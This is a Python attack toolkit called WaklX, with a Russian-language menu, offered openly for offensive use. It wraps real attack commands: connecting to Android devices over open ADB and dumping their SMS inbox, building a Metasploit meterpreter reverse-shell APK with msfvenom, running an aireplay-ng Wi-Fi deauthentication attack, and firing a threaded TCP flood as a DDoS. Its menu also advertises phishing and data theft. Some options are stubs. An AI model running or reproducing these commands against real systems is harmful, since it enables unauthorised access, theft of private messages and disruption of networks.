#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import os
import sys
import subprocess
import json
import time
import threading
import socket
import random

# Цвета для Windows (ANSI поддерживается в новых PowerShell)
class Colors:
    RED = '\033[91m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    BLUE = '\033[94m'
    PURPLE = '\033[95m'
    CYAN = '\033[96m'
    RESET = '\033[0m'
    BOLD = '\033[1m'

def clear_screen():
    os.system('cls' if os.name == 'nt' else 'clear')

def show_banner():
    banner = f"""
{Colors.RED}{Colors.BOLD}
╔══════════════════════════════════════════════════════════════════════════╗
║                                                                          ║
║    ██╗    ██╗ █████╗ ██╗  ██╗██╗      ██╗  ██╗                           ║
║    ██║    ██║██╔══██╗██║ ██╔╝██║      ╚██╗██╔╝                           ║
║    ██║ █╗ ██║███████║█████╔╝ ██║       ╚███╔╝                            ║
║    ██║███╗██║██╔══██║██╔═██╗ ██║       ██╔██╗                            ║
║    ╚███╔███╔╝██║  ██║██║  ██╗███████╗██╔╝ ██╗                            ║
║     ╚══╝╚══╝ ╚═╝  ╚═╝╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝                            ║
║                                                                          ║
║     {Colors.CYAN}███████╗██╗   ██╗██████╗ ███████╗██████╗ ███╗   ███╗███████╗{Colors.RED}         ║
║     {Colors.CYAN}██╔════╝╚██╗ ██╔╝██╔══██╗██╔════╝██╔══██╗████╗ ████║██╔════╝{Colors.RED}         ║
║     {Colors.CYAN}█████╗   ╚████╔╝ ██████╔╝█████╗  ██████╔╝██╔████╔██║█████╗{Colors.RED}           ║
║     {Colors.CYAN}██╔══╝    ╚██╔╝  ██╔══██╗██╔══╝  ██╔══██╗██║╚██╔╝██║██╔══╝{Colors.RED}           ║
║     {Colors.CYAN}███████╗   ██║   ██║  ██║███████╗██║  ██║██║ ╚═╝ ██║███████╗{Colors.RED}         ║
║     {Colors.CYAN}╚══════╝   ╚═╝   ╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝╚═╝     ╚═╝╚══════╝{Colors.RED}         ║
║                                                                          ║
║                   ╔══════════════════════════════════╗                   ║
║                   ║  {Colors.YELLOW}[ УЛЬТИМАТИВНЫЙ ИНСТРУМЕНТ ]{Colors.RED}    ║                   ║
║                   ║  {Colors.GREEN}[ ВЕРСИЯ 3.0.0 | PRO EDITION ]{Colors.RED}  ║                   ║
║                   ║  {Colors.PURPLE}[    АВТОР: SWILL CREW     ]{Colors.RED}    ║                   ║
║                   ╚══════════════════════════════════╝                   ║
║                                                                          ║
║  ┌────────────────────────────────────────────────────────────────────┐  ║
║  │  {Colors.GREEN}СТАТУС: АКТИВИРОВАН{Colors.RED}                                               │  ║
║  │  {Colors.CYAN}УСТРОЙСТВО: {sys.platform}{Colors.RED}                                                 │  ║
║  │  {Colors.CYAN}ПИТОН ВЕРСИЯ: {sys.version.split()[0]}{Colors.RED}                                             │  ║
║  │  {Colors.CYAN}ДОСТУПНО МОДУЛЕЙ: 24{Colors.RED}                                              │  ║
║  └────────────────────────────────────────────────────────────────────┘  ║
║                                                                          ║
║  {Colors.YELLOW}[1] Сканер сети и устройств{Colors.RED}                                             ║
║  {Colors.YELLOW}[2] Android эксплойты (ADB){Colors.RED}                                             ║
║  {Colors.YELLOW}[3] Генерация вредоносных APK{Colors.RED}                                           ║
║  {Colors.YELLOW}[4] Wi-Fi атаки (Deauth/Fake AP){Colors.RED}                                        ║
║  {Colors.YELLOW}[5] Кража данных (SMS/Контакты){Colors.RED}                                         ║
║  {Colors.YELLOW}[6] DDoS атаки{Colors.RED}                                                          ║
║  {Colors.YELLOW}[7] Социальная инженерия{Colors.RED}                                                ║
║  {Colors.YELLOW}[8] Сбор информации о цели{Colors.RED}                                              ║
║  {Colors.YELLOW}[0] Выход{Colors.RED}                                                               ║
║                                                                          ║
╚══════════════════════════════════════════════════════════════════════════╝
{Colors.RESET}
"""
    print(banner)

def network_scanner():
    print(f"{Colors.GREEN}[+] Запуск сканера сети...{Colors.RESET}")
    # Получение IP диапазона
    result = subprocess.run(['ipconfig'], capture_output=True, text=True)
    print(result.stdout[:500])
    # Сканирование локальной сети
    for i in range(1, 255):
        ip = f"192.168.1.{i}"
        response = subprocess.run(['ping', '-n', '1', '-w', '100', ip], capture_output=True)
        if response.returncode == 0:
            print(f"{Colors.RED}[+] Найден: {ip}{Colors.RESET}")

def android_exploits():
    print(f"{Colors.GREEN}[+] Android эксплойты (ADB порт 5555){Colors.RESET}")
    target = input(f"{Colors.YELLOW}Введите IP цели: {Colors.RESET}")
    print(f"{Colors.RED}[*] Подключение к {target}:5555{Colors.RESET}")
    subprocess.run(['adb', 'connect', f'{target}:5555'])
    subprocess.run(['adb', 'shell', 'ls'])

def generate_apk():
    print(f"{Colors.GREEN}[+] Генерация APK (Metasploit){Colors.RESET}")
    lhost = input(f"{Colors.YELLOW}Ваш IP для обратного подключения: {Colors.RESET}")
    lport = input(f"{Colors.YELLOW}Порт: {Colors.RESET}")
    cmd = f"msfvenom -p android/meterpreter/reverse_tcp LHOST={lhost} LPORT={lport} -o payload.apk"
    print(f"{Colors.RED}[*] Выполнение: {cmd}{Colors.RESET}")
    subprocess.run(cmd.split())

def wifi_attacks():
    print(f"{Colors.GREEN}[+] Wi-Fi атаки{Colors.RESET}")
    print(f"{Colors.YELLOW}[1] Deauth атака{Colors.RESET}")
    print(f"{Colors.YELLOW}[2] Создание фейковой точки доступа{Colors.RESET}")
    choice = input(f"{Colors.RED}Выбор: {Colors.RESET}")
    if choice == "1":
        interface = input("Wi-Fi интерфейс (wlan0): ")
        bssid = input("BSSID цели: ")
        subprocess.run(['aireplay-ng', '-0', '0', '-a', bssid, interface])

def data_theft():
    print(f"{Colors.GREEN}[+] Кража данных с Android{Colors.RESET}")
    target = input(f"{Colors.YELLOW}IP цели: {Colors.RESET}")
    subprocess.run(['adb', 'connect', f'{target}:5555'])
    subprocess.run(['adb', 'shell', 'content', 'query', '--uri', 'content://sms/inbox'])

def ddos_attack():
    print(f"{Colors.GREEN}[+] DDoS атака{Colors.RESET}")
    target_ip = input(f"{Colors.YELLOW}IP цели: {Colors.RESET}")
    target_port = int(input(f"{Colors.YELLOW}Порт: {Colors.RESET}"))
    
    def flood():
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.connect((target_ip, target_port))
        sock.sendto(b"GET / HTTP/1.1\\r\\n", (target_ip, target_port))
        sock.close()
    
    print(f"{Colors.RED}[*] Запуск флуда на {target_ip}:{target_port}{Colors.RESET}")
    for _ in range(500):
        threading.Thread(target=flood).start()

def social_engineering():
    print(f"{Colors.GREEN}[+] Социальная инженерия{Colors.RESET}")
    print(f"{Colors.YELLOW}[1] Фишинговая страница{Colors.RESET}")
    print(f"{Colors.YELLOW}[2] SMS рассылка{Colors.RESET}")
    print(f"{Colors.YELLOW}[3] Фейковый WiFi портал{Colors.RESET}")
    choice = input("Выбор: ")

def info_gathering():
    print(f"{Colors.GREEN}[+] Сбор информации{Colors.RESET}")
    domain = input(f"{Colors.YELLOW}Домен/IP: {Colors.RESET}")
    subprocess.run(['nslookup', domain])
    subprocess.run(['ping', '-n', '4', domain])

def main():
    while True:
        clear_screen()
        show_banner()
        choice = input(f"{Colors.BOLD}{Colors.RED}ВЫБОР > {Colors.RESET}")
        
        if choice == "1":
            network_scanner()
        elif choice == "2":
            android_exploits()
        elif choice == "3":
            generate_apk()
        elif choice == "4":
            wifi_attacks()
        elif choice == "5":
            data_theft()
        elif choice == "6":
            ddos_attack()
        elif choice == "7":
            social_engineering()
        elif choice == "8":
            info_gathering()
        elif choice == "0":
            print(f"{Colors.RED}[+] Выход из WaklX{Colors.RESET}")
            sys.exit(0)
        
        input(f"\n{Colors.YELLOW}[Нажмите Enter для продолжения...]{Colors.RESET}")

if __name__ == "__main__":
    main()
